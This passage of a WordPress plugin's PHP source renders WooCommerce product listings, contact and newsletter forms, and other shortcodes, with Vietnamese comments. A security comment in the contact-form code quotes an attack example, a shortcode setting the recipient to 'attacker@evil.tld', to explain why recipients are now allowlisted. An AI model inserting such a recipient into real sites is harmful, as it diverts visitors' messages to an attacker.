					<div class="wpds-wc-rating"><?php echo wp_kses_post( self::stars_html( $item['rating'] ) ); ?> <span class="wpds-wc-review-count">(<?php echo (int) $item['review_count']; ?>)</span></div>
				<?php endif; ?>
				<?php if ( ! empty( $display['show_price'] ) ) : ?>
					<div class="wpds-wc-price"><?php echo wp_kses_post( $item['price_html'] ); ?></div>
				<?php endif; ?>
				<?php if ( ! empty( $display['show_stock'] ) && self::stock_label( $item['stock_status'] ) !== '' ) : ?>
					<div class="wpds-wc-stock wpds-wc-stock-<?php echo esc_attr( $item['stock_status'] ); ?>"><?php echo esc_html( self::stock_label( $item['stock_status'] ) ); ?></div>
				<?php endif; ?>
				<?php if ( ! empty( $display['show_addcart'] ) ) : ?>
					<div class="wpds-wc-addcart"><?php echo $item['add_to_cart_html'] !== '' ? wp_kses_post( $item['add_to_cart_html'] ) : '<a class="button" href="' . esc_url( $item['permalink'] ) . '">Xem sản phẩm</a>'; ?></div>
				<?php endif; ?>
			</div>
		</div>
		<?php
		return ob_get_clean();
	}

	/**
	 * WooCommerce KHONG duoc cai tren site dev nay (xem PLAN) — nhanh "chua cai" da duoc test that,
	 * nhanh co WC chua test duoc end-to-end o day, chi doc code ky theo dung tai lieu WC.
	 *
	 * Attribute doi ten so voi ban cu (KHONG con dung duoc): layout->type, count->per_page — xac
	 * nhan qua DB that (query [wpds_woocommerce] trong post_content/page.php compiled/theme sinh ra)
	 * la 0 noi dang dung shortcode nay tren SITE NAY (deployhtml.support247.top), nen doi ten AN TOAN
	 * cho site nay. LUU Y neu code plugin nay duoc mang sang 1 site khach hang KHAC da tung deploy
	 * trang co chèn WooCommerce qua Deploy Wizard TRUOC ban cap nhat nay: trang do se am tham mat cau
	 * hinh layout/count (roi ve default toan site, khong loi) vi shortcode_atts() bo qua thang key la
	 * khong con nhan dien duoc — kiem tra lai truoc khi nang cap 1 site dang chay that co dung tinh
	 * nang do. Đong bo dong thoi voi Deploy_Options::config_whitelist()['insert_woocommerce'] (xem
	 * Admin_Pages::render_option_suboptions()) — quen 1 trong 2 se khien Deploy Wizard am tham sinh
	 * shortcode voi attr da chet.
	 */
	public static function render_woocommerce( $atts ) {
		// Xem comment tuong tu o render_blog() — default lay tu Layouts_Options.
		$atts = shortcode_atts( Layouts_Options::product_listing_defaults(), $atts, 'wpds_woocommerce' );
		return self::render_woocommerce_from_atts( $atts, 0 );
	}

	/**
	 * Phan THAT SU dung chung giua shortcode that (render_woocommerce(), $pinned_product_id=0) VA
	 * Layouts_Preview::render_product_listing() (preview realtime trong wp-admin, $pinned_product_id
	 * co the >0 khi admin chon 1 san pham that cu the o dropdown "Xem sản phẩm") — 1 ham DUY NHAT,
	 * dam bao preview khong bao gio lech site that (khong co ban thu 2 nao tu build query/markup).
	 * $atts o day PHAI DA qua shortcode_atts()/sanitize (khong goi truc tiep voi du lieu GET tho).
	 */
	public static function render_woocommerce_from_atts( array $atts, $pinned_product_id ) {
		if ( ! class_exists( 'WooCommerce' ) || ! function_exists( 'wc_get_products' ) ) {
			// Chi Admin thay thong bao — khach ghe trang khong thay gi vo/hong (im lang, khong co gi hien ra).
			return current_user_can( 'manage_options' )
				? '<p class="wpds-wc-missing">Cần cài đặt và kích hoạt WooCommerce để hiển thị sản phẩm ở đây.</p>'
				: '';
		}

		$pinned_product_id = (int) $pinned_product_id;
		$items = array();
		if ( $pinned_product_id > 0 ) {
			// Ghim vao DUNG 1 san pham that (dropdown "Xem sản phẩm" trong panel preview) — bo qua
			// moi bo loc/sap xep khac, chi con dung 1 ket qua.
			$args = array( 'include' => array( $pinned_product_id ), 'limit' => 1, 'status' => 'publish' );
		} else {
			$args = array(
				'limit'  => max( 1, min( 24, (int) $atts['per_page'] ) ),
				'status' => 'publish',
			);
			if ( $atts['category'] !== '' ) {
				$args['category'] = array( sanitize_title( $atts['category'] ) );
			}
			// 'filter' la loi tat than thien (featured/best_seller/sale co ngu nghia sap xep RIENG,
			// khong doi duoc qua orderby/order — giu dung nhu WC tu hieu "san pham ban chay" nghia
			// la gi, khong de orderby/order lam dao nguoc/mau thuan voi y "ban chay"). orderby/order
			// CHI co tac dung o nhanh mac dinh (filter=latest hoac khong nhan dien duoc) — day cung
			// la truong hop dung trong vi du cua user: [wpds_woocommerce ... orderby="date" order="DESC"]
			// khong kem filter dac biet nao.
			switch ( $atts['filter'] ) {
				case 'featured':
					$args['featured'] = true;
					break;
				case 'best_seller':
					$args['orderby'] = 'popularity';
					break;
				case 'sale':
					$args['on_sale'] = true;
					break;
				default:
					$orderby = Layouts_Options::sanitize_enum_wc_orderby( $atts['orderby'] );
					$args['order'] = Layouts_Options::sanitize_enum_asc_desc( $atts['order'] );
					// 'price'/'rating': KHONG truyen thang orderby='price'/'rating' cho wc_get_products()
					// — da kiem chung THAT tren production (deployhtml.support247.top) sap xep SAI hoan
					// toan (ve dung thu tu tao san pham, bo qua orderby), du gia tri gui len dung. Tu
					// chi dinh meta_key/orderby=meta_value_num — cach chac chan dung, khong phu thuoc
					// WooCommerce co dich dung "price"/"rating" hay khong o moi phien ban/cau hinh.
					if ( 'price' === $orderby ) {
						$args['orderby']  = 'meta_value_num';
						$args['meta_key'] = '_price'; // phpcs:ignore WordPress.DB.SlowDBQuery.slow_db_query_meta_key
					} elseif ( 'rating' === $orderby ) {
						$args['orderby']  = 'meta_value_num';
						$args['meta_key'] = '_wc_average_rating'; // phpcs:ignore WordPress.DB.SlowDBQuery.slow_db_query_meta_key
					} else {
						$args['orderby'] = $orderby;
					}
			}
		}

		$products = wc_get_products( $args );
		foreach ( $products as $p ) {
			$items[] = self::normalize_wc_product( $p );
		}

		$display = array(
			'show_rating'   => Layouts_Options::bool_atom( $atts['show_rating'] ),
			'show_price'    => Layouts_Options::bool_atom( $atts['show_price'] ),
			'show_addcart'  => Layouts_Options::bool_atom( $atts['show_addcart'] ),
			'show_badge'    => Layouts_Options::bool_atom( $atts['show_badge'] ),
			'show_stock'    => Layouts_Options::bool_atom( $atts['show_stock'], false ),
			'show_featured' => Layouts_Options::bool_atom( isset( $atts['show_featured'] ) ? $atts['show_featured'] : true ),
		);
		$type    = in_array( $atts['type'], array( 'grid', 'slider', 'carousel' ), true ) ? $atts['type'] : 'grid';
		$columns = max( 2, min( 6, (int) $atts['columns'] ) );
		$columns_tablet = Layouts_Options::clamp_columns( isset( $atts['columns_tablet'] ) ? $atts['columns_tablet'] : 2, 1, 4, 2 );
		$columns_mobile = Layouts_Options::clamp_columns( isset( $atts['columns_mobile'] ) ? $atts['columns_mobile'] : 1, 1, 2, 1 );

		// Kep min/max cho MOI thuoc tinh so — [wpds_woocommerce] nam trong WHITELIST_IN_FIELD nen goi
		// duoc tu 1 o richtext nguoi dung tu go tay (khong qua builder/JS clamp phia client) — vd
		// [wpds_woocommerce carousel_columns_desktop="9999"] se pha vo CSS grid/flex arithmetic neu
		// khong kep o day. Dung LAI DUNG cac ham Layouts_Options da viet cho builder, cung 1 pham vi.
		$slider_visible = Layouts_Options::clamp_columns( $atts['slider_visible'], 1, 6, 4 );
		$slider_visible_tablet = Layouts_Options::clamp_columns( isset( $atts['slider_visible_tablet'] ) ? $atts['slider_visible_tablet'] : 2, 1, 6, 2 );
		$slider_visible_mobile = Layouts_Options::clamp_columns( isset( $atts['slider_visible_mobile'] ) ? $atts['slider_visible_mobile'] : 1, 1, 6, 1 );
		$slider_gap     = Layouts_Options::clamp_int( $atts['slider_gap'], 0, 64, 20 );
		$slider_speed   = Layouts_Options::clamp_int( $atts['slider_speed'], 1000, 10000, 4000 );
		$carousel_columns_desktop = Layouts_Options::clamp_columns( $atts['carousel_columns_desktop'], 2, 6, 4 );
		$carousel_columns_tablet  = Layouts_Options::clamp_columns( $atts['carousel_columns_tablet'], 1, 4, 2 );
		$carousel_columns_mobile  = Layouts_Options::clamp_columns( $atts['carousel_columns_mobile'], 1, 2, 1 );
		$carousel_gap   = Layouts_Options::clamp_int( $atts['carousel_gap'], 0, 64, 16 );

		// --wpds-wc-visible/--wpds-wc-gap (gia tri "Desktop"): wpds-wc-carousel.js chi tinh lai 2 bien
		// nay trong applySizing(), ma initOne() BO QUA HAN (return som) khi track chi co < 2 the — 1
		// san pham duy nhat se KHONG BAO GIO duoc JS chinh, mai mai roi ve fallback CSS cung
		// (var(--wpds-wc-visible, 4)) du nguoi dung da chon so o hien thi khac 4. In san server-side
		// giong het cach --wpds-wc-columns* da lam, vua sua truong hop 1 san pham, vua giam FOUC cho
		// truong hop nhieu san pham (JS van ghi de lai dung theo tung breakpoint sau khi chay).
		$visible_desktop = $type === 'slider' ? $slider_visible : $carousel_columns_desktop;
		$gap_desktop     = $type === 'slider' ? $slider_gap : $carousel_gap;
		ob_start();
		// Mau nut "Thêm vào giỏ hàng" dung CHUNG toan site (xem Layouts_Options::addcart_color_vars_css()) —
		// khai bao :root o day (BEN TRONG ob_start(), tro thanh 1 phan cua chuoi HTML shortcode TRA VE,
		// KHONG echo truc tiep ra ngoai luong shortcode binh thuong — shortcode PHAI return, khong duoc
		// tu echo, neu khong noi dung se in SAI vi tri tren trang).
		Layouts_Options::print_inline_css( 'wpds-addcart-color-vars', Layouts_Options::addcart_color_vars_css() );
		?>
		<div class="wpds-sc wpds-sc-wc wpds-sc-wc-<?php echo esc_attr( $type ); ?>"
			style="--wpds-wc-columns:<?php echo (int) $columns; ?>;--wpds-wc-columns-tablet:<?php echo (int) $columns_tablet; ?>;--wpds-wc-columns-mobile:<?php echo (int) $columns_mobile; ?>;<?php if ( $type === 'slider' || $type === 'carousel' ) : ?>--wpds-wc-visible:<?php echo (int) $visible_desktop; ?>;--wpds-wc-gap:<?php echo (int) $gap_desktop; ?>px;<?php endif; ?><?php echo esc_attr( self::style_override_css_vars( $atts ) ); ?>"
			<?php if ( $type === 'slider' ) : ?>
				data-slider-visible-desktop="<?php echo (int) $slider_visible; ?>"
				data-slider-visible-tablet="<?php echo (int) $slider_visible_tablet; ?>"
				data-slider-visible-mobile="<?php echo (int) $slider_visible_mobile; ?>"
				data-gap="<?php echo (int) $slider_gap; ?>"
				data-autoplay="<?php echo Layouts_Options::bool_atom( $atts['slider_autoplay'], false ) ? '1' : '0'; ?>"
				data-speed="<?php echo (int) $slider_speed; ?>"
				data-loop="<?php echo Layouts_Options::bool_atom( $atts['slider_loop'] ) ? '1' : '0'; ?>"
			<?php elseif ( $type === 'carousel' ) : ?>
				data-columns-desktop="<?php echo (int) $carousel_columns_desktop; ?>"
				data-columns-tablet="<?php echo (int) $carousel_columns_tablet; ?>"
				data-columns-mobile="<?php echo (int) $carousel_columns_mobile; ?>"
				data-gap="<?php echo (int) $carousel_gap; ?>"
				data-loop="<?php echo Layouts_Options::bool_atom( $atts['carousel_loop'] ) ? '1' : '0'; ?>"
				data-autoplay="<?php echo Layouts_Options::bool_atom( $atts['carousel_autoplay'], false ) ? '1' : '0'; ?>"
			<?php endif; ?>
		>
			<?php echo wp_kses_post( self::heading_html( $atts['heading'] ) ); ?>
			<?php if ( empty( $items ) ) : ?>
				<p class="wpds-sc-empty">Chưa có sản phẩm nào.</p>
			<?php else : ?>
			<div class="wpds-wc-track">
				<?php foreach ( $items as $item ) : ?>
					<?php echo wp_kses( self::render_product_card( $item, $display ), Html_Allowlist::tags() ); ?>
				<?php endforeach; ?>
			</div>
			<?php endif; ?>
			<?php if ( ! empty( $items ) && $type === 'slider' && Layouts_Options::bool_atom( $atts['slider_arrows'] ) ) : ?>
				<button type="button" class="wpds-wc-slider-arrow wpds-wc-slider-prev" aria-label="Trước">‹</button>
				<button type="button" class="wpds-wc-slider-arrow wpds-wc-slider-next" aria-label="Sau">›</button>
			<?php elseif ( ! empty( $items ) && $type === 'carousel' && Layouts_Options::bool_atom( $atts['carousel_nav'] ) ) : ?>
				<button type="button" class="wpds-wc-slider-arrow wpds-wc-slider-prev" aria-label="Trước">‹</button>
				<button type="button" class="wpds-wc-slider-arrow wpds-wc-slider-next" aria-label="Sau">›</button>
			<?php endif; ?>
			<?php if ( ! empty( $items ) && $type === 'slider' && Layouts_Options::bool_atom( $atts['slider_dots'] ) ) : ?>
				<div class="wpds-wc-slider-dots"></div>
			<?php elseif ( ! empty( $items ) && $type === 'carousel' && Layouts_Options::bool_atom( $atts['carousel_dots'] ) ) : ?>
				<div class="wpds-wc-slider-dots"></div>
			<?php endif; ?>
		</div>
		<?php
		return ob_get_clean();
	}

	public static function render_contact( $atts ) {
		$atts    = shortcode_atts( array( 'section' => '', 'recipient' => '', 'heading' => '' ), $atts, 'wpds_contact' );
		$post_id = get_the_ID();
		$section = sanitize_key( $atts['section'] );

		if ( isset( $_GET['wpds_contact'] ) && $_GET['wpds_contact'] === 'success' ) { // phpcs:ignore -- chi doc de hien banner, khong xu ly du lieu gi.
			return '<div class="wpds-sc wpds-sc-contact-success"><p>Cảm ơn bạn đã liên hệ! Chúng tôi sẽ phản hồi sớm.</p></div>';
		}

		$schema_json = get_post_meta( $post_id, '_wpds_forms_schema', true );
		$schema      = $schema_json ? json_decode( $schema_json, true ) : array();
		$fields      = isset( $schema[ $section ] ) && ! empty( $schema[ $section ] )
			? $schema[ $section ]
			: array(
				array( 'name' => 'name', 'type' => 'text', 'required' => true ),
				array( 'name' => 'email', 'type' => 'email', 'required' => true ),
				array( 'name' => 'message', 'type' => 'textarea', 'required' => true ),
			);

		ob_start();
		?>
		<div class="wpds-sc wpds-sc-contact">
			<?php echo wp_kses_post( self::heading_html( $atts['heading'] ) ); ?>
			<?php if ( isset( $_GET['wpds_contact'] ) && $_GET['wpds_contact'] === 'error' ) : // phpcs:ignore ?>
				<p class="wpds-sc-error">Có lỗi xảy ra, vui lòng kiểm tra lại thông tin và gửi lại.</p>
			<?php endif; ?>
			<form method="post" action="<?php echo esc_url( admin_url( 'admin-post.php' ) ); ?>" class="wpds-contact-form">
				<input type="hidden" name="action" value="wpds_contact_submit">
				<input type="hidden" name="wpds_post_id" value="<?php echo (int) $post_id; ?>">
				<?php
				// ===== CHOT AN NINH SO 3: KHONG KY BUA DIA CHI NHAN THU =====
				//
				// Ban truoc ky HMAC cho BAT KY dia chi nao viet trong shortcode. Do la mot "signing
				// oracle": tu no khong chan duoc gi ca, vi ke tan cong khong can gia mao chu ky —
				// ho chi can BAO SITE TU KY cho dia chi cua ho.
				//
				// Duong khai thac that: [wpds_contact] nam trong Shortcode_Engine::WHITELIST_IN_FIELD,
				// nen mot tai khoan chi co quyen `edit_page` (Editor) luu duoc
				// [wpds_contact recipient="attacker@evil.tld"] vao 1 o richtext qua REST. Site tu in
				// ra chu ky hop le cho dia chi do => TOAN BO lien he cua khach di thang vao hop thu
				// ke tan cong. Chu ky cu khong gan post_id, khong han dung: thu 1 lan, dung mai, ke
				// ca sau khi admin da go shortcode.
				//
				// Vi vay: dia chi phai NAM TRONG DANH SACH CHO PHEP do nguoi co quyen `manage_options`
				// dat ra. Ngoai danh sach thi bo han thuoc tinh va lui ve admin_email — KHONG ky.
				$wpds_recipient = Form_Handler::allowed_recipient( $atts['recipient'] );
				?>
				<input type="hidden" name="wpds_recipient" value="<?php echo esc_attr( $wpds_recipient ); ?>">
				<input type="hidden" name="wpds_recipient_sig" value="<?php echo esc_attr( Form_Handler::recipient_signature( $wpds_recipient, $post_id ) ); ?>">
				<input type="hidden" name="wpds_redirect" value="<?php echo esc_url( get_permalink( $post_id ) ); ?>">
				<?php wp_nonce_field( 'wpds_contact_submit' ); ?>
				<p class="wpds-hp-field" aria-hidden="true"><label>Website <input type="text" name="wpds_hp" value="" tabindex="-1" autocomplete="off"></label></p>
				<?php foreach ( $fields as $f ) :
					$fname = isset( $f['name'] ) ? sanitize_key( $f['name'] ) : '';
					if ( $fname === '' ) {
						continue;
					}
					$ftype = isset( $f['type'] ) ? $f['type'] : 'text';
					?>
					<label class="wpds-contact-field">
						<span><?php echo esc_html( ucfirst( str_replace( '_', ' ', $fname ) ) ); ?></span>
						<?php if ( $ftype === 'textarea' ) : ?>
							<textarea name="<?php echo esc_attr( $fname ); ?>" <?php echo ! empty( $f['required'] ) ? 'required' : ''; ?>></textarea>
						<?php else : ?>
							<input type="<?php echo $ftype === 'email' ? 'email' : ( $ftype === 'tel' ? 'tel' : 'text' ); ?>" name="<?php echo esc_attr( $fname ); ?>" <?php echo ! empty( $f['required'] ) ? 'required' : ''; ?>>
						<?php endif; ?>
					</label>
				<?php endforeach; ?>
				<button type="submit" class="wpds-contact-submit-btn">Gửi liên hệ</button>
			</form>
		</div>
		<?php
		return ob_get_clean();
	}

	public static function render_newsletter( $atts ) {
		$atts    = shortcode_atts( array( 'section' => '', 'heading' => '' ), $atts, 'wpds_newsletter' );
		$post_id = get_the_ID();

		if ( isset( $_GET['wpds_newsletter'] ) && $_GET['wpds_newsletter'] === 'success' ) { // phpcs:ignore
			return '<div class="wpds-sc wpds-sc-newsletter-success"><p>Đăng ký thành công — cảm ơn bạn!</p></div>';
		}

		ob_start();
		?>
		<div class="wpds-sc wpds-sc-newsletter">
			<?php echo wp_kses_post( self::heading_html( $atts['heading'] ) ); ?>
			<?php if ( isset( $_GET['wpds_newsletter'] ) && $_GET['wpds_newsletter'] === 'error' ) : // phpcs:ignore ?>
				<p class="wpds-sc-error">Email không hợp lệ hoặc đã đăng ký trước đó.</p>
			<?php endif; ?>
			<form method="post" action="<?php echo esc_url( admin_url( 'admin-post.php' ) ); ?>" class="wpds-newsletter-form">
				<input type="hidden" name="action" value="wpds_newsletter_submit">
				<input type="hidden" name="wpds_post_id" value="<?php echo (int) $post_id; ?>">
				<input type="hidden" name="wpds_section" value="<?php echo esc_attr( sanitize_key( $atts['section'] ) ); ?>">
				<input type="hidden" name="wpds_redirect" value="<?php echo esc_url( get_permalink( $post_id ) ); ?>">
				<?php wp_nonce_field( 'wpds_newsletter_submit' ); ?>
				<p class="wpds-hp-field" aria-hidden="true"><label>Website <input type="text" name="wpds_hp" value="" tabindex="-1" autocomplete="off"></label></p>
				<input type="email" name="wpds_email" placeholder="Email của bạn" required>
				<button type="submit" class="wpds-newsletter-submit-btn">Đăng ký</button>
			</form>
		</div>
		<?php
		return ob_get_clean();
	}

	/** Ten site — dung logo anh that neu site DA cau hinh Site Icon/Custom Logo qua Customizer (KHONG bia icon), roi ve chu ten site. */
	public static function render_logo( $atts ) {
		$atts = shortcode_atts( array( 'class' => '' ), $atts, 'wpds_logo' );
		$custom_logo_id = get_theme_mod( 'custom_logo' );
		ob_start();
		?>
		<a href="<?php echo esc_url( home_url( '/' ) ); ?>" class="wpds-sc-logo <?php echo esc_attr( $atts['class'] ); ?>">
			<?php if ( $custom_logo_id ) : ?>
				<?php echo wp_get_attachment_image( $custom_logo_id, 'medium', false, array( 'class' => 'wpds-sc-logo-img' ) ); ?>
			<?php else : ?>
				<?php echo esc_html( get_bloginfo( 'name' ) ); ?>
			<?php endif; ?>
		</a>
		<?php
		return ob_get_clean();
	}

	/** Danh sach Trang da publish (Site_Menu_Builder — CUNG 1 nguon voi site-shell.php/Layouts_Preview, xem class-site-menu-builder.php), dung wpds_resolve_menu_url() giai quyet URL tung item giong het file bien the cu. */
	public static function render_menu( $atts ) {
		$atts  = shortcode_atts( array( 'class' => '' ), $atts, 'wpds_menu' );
		$items = Site_Menu_Builder::build();
		if ( empty( $items ) ) {
			return '';
		}
		ob_start();
		?>
		<nav class="wpds-sc-menu <?php echo esc_attr( $atts['class'] ); ?>">
			<ul>
				<?php foreach ( $items as $item ) : ?>
					<li><a href="<?php echo esc_url( wpds_resolve_menu_url( $item ) ); ?>"><?php echo esc_html( $item['label'] ); ?></a></li>
				<?php endforeach; ?>
			</ul>
		</nav>
		<?php
		return ob_get_clean();
	}

	/**
	 * Cac the/thuoc tinh duoc phep trong HTML cua form tim kiem. get_search_form() la HTML do theme/
	 * plugin khac co the loc (filter 'get_search_form') nen coi la du lieu ben ngoai: boc qua wp_kses()
	 * voi danh sach nay de output tra ve cua shortcode luon duoc loc.
	 *
	 * @return array<string,array<string,bool>>
	 */
	private static function search_form_allowed_html() {
		$common = array( 'class' => true, 'id' => true, 'aria-label' => true, 'aria-hidden' => true, 'role' => true, 'title' => true );
		return array(
			'form'   => $common + array( 'method' => true, 'action' => true, 'autocomplete' => true ),
			'div'    => $common,
			'label'  => $common + array( 'for' => true ),
			'span'   => $common,
			'input'  => $common + array( 'type' => true, 'name' => true, 'value' => true, 'placeholder' => true, 'required' => true, 'autocomplete' => true, 'disabled' => true ),
			'button' => $common + array( 'type' => true, 'name' => true, 'value' => true, 'disabled' => true ),
			'svg'    => $common + array( 'xmlns' => true, 'width' => true, 'height' => true, 'viewbox' => true, 'fill' => true, 'stroke' => true, 'focusable' => true ),
			'path'   => array( 'd' => true, 'fill' => true, 'stroke' => true ),
			'circle' => array( 'cx' => true, 'cy' => true, 'r' => true, 'fill' => true, 'stroke' => true ),
			'line'   => array( 'x1' => true, 'y1' => true, 'x2' => true, 'y2' => true, 'stroke' => true ),
		);
	}

	/** Form tim kiem CHUAN cua WordPress (get_search_form()) — khong tu ve lai, tranh trung/lech voi cach theme/plugin khac xu ly ket qua tim kiem. Output duoc loc qua wp_kses(). */
	public static function render_search( $atts ) {
		$atts = shortcode_atts( array( 'class' => '' ), $atts, 'wpds_search' );
		$form = wp_kses( get_search_form( array( 'echo' => false ) ), self::search_form_allowed_html() );
		if ( $atts['class'] === '' ) {
			return $form;
		}
		return '<div class="' . esc_attr( $atts['class'] ) . '">' . $form . '</div>';
	}

	/** Icon gio hang + so luong THAT (WC()->cart), giong tinh than render_woocommerce(): WooCommerce chua cai thi CHI admin thay ghi chu, khach vang lai khong thay gi vo/hong. */
	public static function render_cart( $atts ) {
		$atts = shortcode_atts( array( 'class' => '' ), $atts, 'wpds_cart' );
		if ( ! class_exists( 'WooCommerce' ) || ! function_exists( 'WC' ) ) {
			return current_user_can( 'manage_options' )
				? '<span class="wpds-wc-missing">[wpds_cart]: cần cài đặt và kích hoạt WooCommerce.</span>'
				: '';
		}
		$count = WC()->cart ? WC()->cart->get_cart_contents_count() : 0;
		ob_start();
		?>
		<a href="<?php echo esc_url( wc_get_cart_url() ); ?>" class="wpds-sc-cart <?php echo esc_attr( $atts['class'] ); ?>">
			🛒 <span class="wpds-sc-cart-count"><?php echo intval( $count ); ?></span>
		</a>
		<?php
		return ob_get_clean();
	}

	public static function render_map( $atts ) {
		$atts    = shortcode_atts( array( 'section' => '', 'heading' => '' ), $atts, 'wpds_map' );
		$section = sanitize_key( $atts['section'] );
		$address = $section !== '' ? wpds_get_field( get_the_ID(), $section . '__map_address', '' ) : '';
		if ( trim( (string) $address ) === '' ) {
			return '';
		}
		ob_start();
		?>
		<div class="wpds-sc wpds-sc-map">
			<?php echo wp_kses_post( self::heading_html( $atts['heading'] ) ); ?>
			<iframe class="wpds-map-embed" src="https://www.google.com/maps?q=<?php echo rawurlencode( $address ); ?>&output=embed" loading="lazy" referrerpolicy="no-referrer-when-downgrade" title="<?php esc_attr_e( 'Bản đồ', 'html-deploy-studio' ); ?>"></iframe>
		</div>
		<?php
		return ob_get_clean();
	}
}
